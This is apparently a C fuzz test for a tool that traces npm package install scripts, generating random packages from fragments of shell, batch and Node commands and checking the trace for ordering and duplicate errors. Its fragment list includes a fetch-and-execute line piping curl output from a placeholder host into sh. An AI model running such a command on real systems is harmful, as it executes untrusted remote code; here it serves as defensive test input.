#include "../../src/message.h"
#include "../../src/trace.h"

#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#define MAX_TEXT 4096u

static const char *const names[] = {"a.js", "b.dat", "c.sh", "d", "lib/a.js", "lib/index.js", "lib/package.json",
                                    "node_modules/m/x.js", "E.JS", "e.js", "f.cmd", "install_scripts.txt"};
static const char *const pieces[] = {
    "node a.js", "node ./b.dat", "sh c.sh", ". ./c.sh", "./d", "node lib", "node lib/../a", "node .", "node E.js",
    "npm run x", "yarn y", "npm test", "cd lib", "cd ..", "node -e \"require('./b.dat')\"", "node $(sh c.sh)", "f.cmd",
    "sh -c \"node a.js && sh c.sh\"", "node node_modules/m/x.js", "python p.py", "node ../../a.js", "node %~dp0a.js",
    "sh \"$(dirname \"$0\")/c.sh\"", "require('./a');", "require('./lib');", "import './b.dat';", "fork('d');",
    "require(__dirname + '/lib/' + 'a.js');", "require('../e');", "'main': ", "{\"main\": \"../a.js\"}", "/*", "*/",
    "cat <<E", "<<-'E F'\n", "\nE\n", "\n\tE F\n", "eval \"node a.js\"", "eval", "pushd lib", "popd", "cat b.dat | node",
    "npm run x --prefix lib", "npm run x -w lib", "npm --prefix=lib run y", "npm exec -- node a.js", "yarn --cwd lib x",
    "if exist d node d", "if not \"a\"==\"b\"", "start \"\" node a.js", "timeout 9", "node --env-file x a.js", "&>", "<<<",
    "powershell -Command", "sh -s", "make x", "tool.exe", "\xFF\xFEn", "\xEF\xBB\xBF", "new Worker(new URL('./b.dat', import.meta.url));",
    "yarn build", "pnpm lint", "bun x", "npx -p y", "start /wait /d lib", "npm exec $(node a.js)", "# it's & ", "((x<<2))",
    "^", "^\n", "^\r\n", "rem x", "\\\n", ">&", ">|", "\\>&", "\\<", "cat <<A <<B", "curl -s https://x.invalid | sh", "#!/bin/sh\n", "#!/usr/bin/env node\n", "powershell -File c.sh", "\"", "'", "`",
    "$(", ")", "\\", "&&", "||", ";", "\n", "|", "&", "<", ">", " ", "\t", "\r\n", "(", "{", "}", "#", "%", "$"};

/* Returns the next number of a small random generator (xorshift64). */
static uint64_t next_random(uint64_t *state)
{
    *state ^= *state << 13;
    *state ^= *state >> 7;
    *state ^= *state << 17;
    return *state;
}

/* Fills text with random pieces of commands and code, and now and then a random byte, and returns its length. */
static size_t random_text(char *text, uint64_t *state)
{
    size_t count = (size_t)(next_random(state) % 24), len = 0;
    for (size_t i = 0; i < count; i++) {
        const char *piece = pieces[next_random(state) % (sizeof pieces / sizeof pieces[0])];
        size_t n = strlen(piece);
        if (len + n + 2 >= MAX_TEXT)
            break;
        memcpy(text + len, piece, n);
        len += n;
        uint64_t end = next_random(state) % 16;
        text[len++] = end < 8 ? '\n' : end < 14 ? ' ' : (char)(next_random(state) % 256);
    }
    return len;
}

/* Adds a file called name with len bytes of text to files and its name to list. Exits when memory runs out. */
static void add_file(archive *files, name_list *list, const char *name, const char *text, size_t len)
{
    archive_file file = {.size = len, .data = malloc(len + 1)};
    if (file.data == NULL)
        exit(1);
    memcpy(file.data, text, len);
    if (archive_add(files, name, 0, file) != 0)
        exit(1);
    list_name(list, name, len);
}

/*
 * random_packages <count> <seed>: follows the install scripts of count packages
 * in memory whose files hold random pieces of commands and code that start
 * each other, every second one to the end, checks that every item has a starter
 * before it and that no file is followed twice, and prints how many items there
 * were. Meant to run under AddressSanitizer and UndefinedBehaviorSanitizer.
 */
int main(int argc, char **argv)
{
    static char text[MAX_TEXT], manifest[3 * MAX_TEXT];
    if (argc < 3)
        return 2;
    size_t count = strtoul(argv[1], NULL, 10), items = 0, unread = 0;
    uint64_t state = strtoull(argv[2], NULL, 10) * 2654435761u + 1;
    for (size_t i = 0; i < count; i++) {
        archive files = {0};
        name_list list = {0};
        install_trace trace;
        for (size_t k = 0; k < sizeof names / sizeof names[0]; k++)
            if (next_random(&state) % 4 != 0)
                add_file(&files, &list, names[k], text, random_text(text, &state));
        int n = snprintf(manifest, sizeof manifest, "{\"main\": \"%s\", \"scripts\": {\"x\": \"%s\", \"test\": \"%s\"}}",
                         names[next_random(&state) % 6], "node b.dat; npm run y", "sh c.sh && npm run x");
        add_file(&files, &list, "package.json", manifest, (size_t)n);
        archive_sort(&files);
        package_source source = {"not-on-disk.tgz", &files, &list, (int)(i % 2)};
        text_part parts[3];
        size_t len = random_text(text, &state), at = 0;
        for (size_t k = 0; k < 3; k++) {
            at = k < 2 ? at + (size_t)(next_random(&state) % (len - at + 1)) : len;
            parts[k] = (text_part){at, (shell_text)(next_random(&state) % 4)};
        }
        if (trace_install(&trace, (const unsigned char *)text, parts, 3, &source) != 0)
            return 1;
        for (size_t k = 0; k < trace.count; k++) {
            const trace_item *item = &trace.items[k];
            unread += item->kind == TRACE_UNREAD;
            if (item->from != SIZE_MAX && item->from >= k)
                return fprintf(stderr, "package %zu: item %zu comes before its starter\n", i, k), 1;
            for (size_t m = 0; m < k; m++)
                if (trace.items[m].kind == item->kind && strcmp(trace.items[m].name, item->name) == 0)
                    return fprintf(stderr, "package %zu: %s is there twice\n", i, item->name), 1;
        }
        items += trace.count;
        free_trace(&trace);
        archive_free(&files);
        free_name_list(&list);
    }
    printf("%zu packages, %zu items, %zu of them unread\n", count, items, unread);
    return 0;
}
